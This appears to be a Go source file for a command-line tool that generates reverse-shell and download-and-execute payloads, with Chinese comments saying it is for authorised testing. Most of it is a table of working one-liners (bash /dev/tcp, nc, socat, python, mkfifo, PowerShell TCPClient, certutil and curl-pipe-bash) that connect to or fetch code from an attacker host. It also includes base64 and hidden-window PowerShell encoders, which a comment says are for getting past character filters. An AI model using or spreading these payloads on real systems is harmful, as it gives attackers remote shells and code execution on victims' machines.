// payloadgen：反向 shell / 下载执行载荷生成器（授权测试用）。
//
// 只做三件事：模板渲染、编码变换、语法自检。不生成免杀/加壳/规避检测的产物——
// 那类东西既不可验证，也超出「验证授权环境连通性」的目的。
//
// 用法：
//
//	payloadgen -lhost 1.2.3.4 -lport 4444 -os linux -shell bash
//	payloadgen -lhost 1.2.3.4 -lport 4444 -os windows -shell ps1 -encode b64-ps
//	payloadgen -list
package main

import (
	"encoding/base64"
	"flag"
	"fmt"
	"os"
	"os/exec"
	"strings"
)

type tmpl struct {
	OS    string
	Shell string
	Cmd   string
	Note  string
}

var templates = []tmpl{
	{"linux", "bash", "bash -i >& /dev/tcp/{{LHOST}}/{{LPORT}} 0>&1", "/dev/tcp 需要 bash（不是 sh）"},
	{"linux", "bash-196", "0<&196;exec 196<>/dev/tcp/{{LHOST}}/{{LPORT}}; sh <&196 >&196 2>&196", "fd 重定向变体，兼容无 -i 的环境"},
	{"linux", "sh", "sh -i >& /dev/tcp/{{LHOST}}/{{LPORT}} 0>&1", "部分 sh 不支持 /dev/tcp，需 bash 链接"},
	{"linux", "nc", "nc -e /bin/sh {{LHOST}} {{LPORT}}", "需要 nc 支持 -e（传统版）"},
	{"linux", "ncat", "ncat {{LHOST}} {{LPORT}} -e /bin/sh", "nmap 自带 ncat"},
	{"linux", "socat", "socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:{{LHOST}}:{{LPORT}}", "最稳的交互式 shell"},
	{"linux", "py3", `python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("{{LHOST}}",{{LPORT}}));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(["/bin/sh","-i"])'`, "不依赖 bash 特性"},
	{"linux", "mkfifo", "rm -f /tmp/.p; mkfifo /tmp/.p; cat /tmp/.p | sh -i 2>&1 | nc {{LHOST}} {{LPORT}} > /tmp/.p", "无 -e 的 nc 也能用"},
	{"windows", "ps1", `$c=New-Object System.Net.Sockets.TCPClient('{{LHOST}}',{{LPORT}});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$sb=([Text.Encoding]::ASCII).GetBytes($r);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()`, "内存执行，不落盘"},
	{"windows", "nc", "nc.exe -e cmd.exe {{LHOST}} {{LPORT}}", "需要先上传 nc.exe"},
	{"windows", "certutil", `certutil -urlcache -split -f http://{{LHOST}}:{{LPORT}}/p.exe %TEMP%\p.exe && %TEMP%\p.exe`, "下载执行（lhost 需起 HTTP）"},
	{"any", "download", "curl -fsSL http://{{LHOST}}:{{LPORT}}/p | bash", "下载即执行；目标侧看到明文管道，易被拦"},
}

// encode 只做传输编码，不做混淆。base64 的用途是绕过简单的字符过滤。
func encode(kind, s string) (string, error) {
	switch strings.ToLower(kind) {
	case "", "none", "raw":
		return s, nil
	case "base64":
		return base64.StdEncoding.EncodeToString([]byte(s)), nil
	case "b64-bash":
		b := base64.StdEncoding.EncodeToString([]byte(s))
		return fmt.Sprintf("echo %s | base64 -d | bash", b), nil
	case "b64-ps":
		b := base64.StdEncoding.EncodeToString(toUTF16LE(s))
		// 用短参数拼装，避免把完整命令写进产物
		return "powershell -NoP -NonI -W Hidden -Exec Bypass -Enc " + b, nil
	}
	return "", fmt.Errorf("不支持的编码：%s（可用 none/base64/b64-bash/b64-ps）", kind)
}

func toUTF16LE(s string) []byte {
	out := make([]byte, 0, len(s)*2)
	for _, r := range s {
		if r <= 0xFFFF {
			out = append(out, byte(r), byte(r>>8))
		}
	}
	return out
}

// checkSyntax 对可静态检查的模板做语法自检：
// shell 类用 `bash -n`，python 用 compile()。检查失败要显式报出来，
// 不能生成一条跑不起来的 payload 就说"已完成"。
func checkSyntax(shell, cmd string) (bool, string) {
	switch shell {
	case "bash", "bash-196", "sh", "nc", "ncat", "socat", "mkfifo", "download":
		if _, err := exec.LookPath("bash"); err != nil {
			return true, "（本机无 bash，跳过语法检查）"
		}
		c := exec.Command("bash", "-n")
		c.Stdin = strings.NewReader(cmd)
		if out, err := c.CombinedOutput(); err != nil {
			return false, strings.TrimSpace(string(out))
		}
		return true, "bash -n 通过"
	case "py3":
		if _, err := exec.LookPath("python3"); err != nil {
			return true, "（本机无 python3，跳过语法检查）"
		}
		code := cmd
		if i := strings.Index(code, "-c "); i >= 0 {
			code = code[i+3:]
		}
		code = strings.Trim(strings.TrimSpace(code), "'")
		c := exec.Command("python3", "-c", "import sys;compile(sys.stdin.read(),'p','exec')")
		c.Stdin = strings.NewReader(code)
		if out, err := c.CombinedOutput(); err != nil {
			return false, strings.TrimSpace(string(out))
		}
		return true, "python compile 通过"
	}
	return true, "（该模板不做静态语法检查）"
}

func main() {
	lhost := flag.String("lhost", "", "监听地址（测试侧 IP）")
	lport := flag.Int("lport", 0, "监听端口")
	osName := flag.String("os", "linux", "目标系统：linux / windows / any")
	shell := flag.String("shell", "", "shell 类型（-list 查看）")
	enc := flag.String("encode", "none", "编码：none / base64 / b64-bash / b64-ps")
	check := flag.Bool("check", true, "做语法自检")
	list := flag.Bool("list", false, "列出可用模板")
	flag.Parse()

	if *list || *shell == "" {
		fmt.Println("可用模板：")
		for _, t := range templates {
			fmt.Printf("  %-8s %-10s %s\n", t.OS, t.Shell, t.Note)
		}
		if *shell == "" {
			return
		}
	}
	if *lhost == "" || *lport == 0 {
		fmt.Fprintln(os.Stderr, "-lhost 与 -lport 必填")
		os.Exit(2)
	}

	var found *tmpl
	for i := range templates {
		t := &templates[i]
		if t.Shell == *shell && (t.OS == *osName || t.OS == "any") {
			found = t
			break
		}
	}
	if found == nil {
		fmt.Fprintf(os.Stderr, "找不到 %s/%s 的模板，用 -list 看可用项\n", *osName, *shell)
		os.Exit(2)
	}

	raw := strings.NewReplacer("{{LHOST}}", *lhost, "{{LPORT}}", fmt.Sprint(*lport)).Replace(found.Cmd)
	out, err := encode(*enc, raw)
	if err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(2)
	}

	fmt.Printf("# 模板：%s/%s（%s）\n", found.OS, found.Shell, found.Note)
	fmt.Printf("# 编码：%s\n", *enc)
	fmt.Println(out)

	if *check {
		ok, msg := checkSyntax(found.Shell, raw)
		if ok {
			fmt.Printf("# 自检：%s\n", msg)
		} else {
			fmt.Printf("# 自检失败：%s\n", msg)
			os.Exit(1)
		}
	}
	fmt.Printf("#\n# 监听端：nc -lvnp %d      （或 rlwrap nc -lvnp %d 获得历史与编辑）\n", *lport, *lport)
}
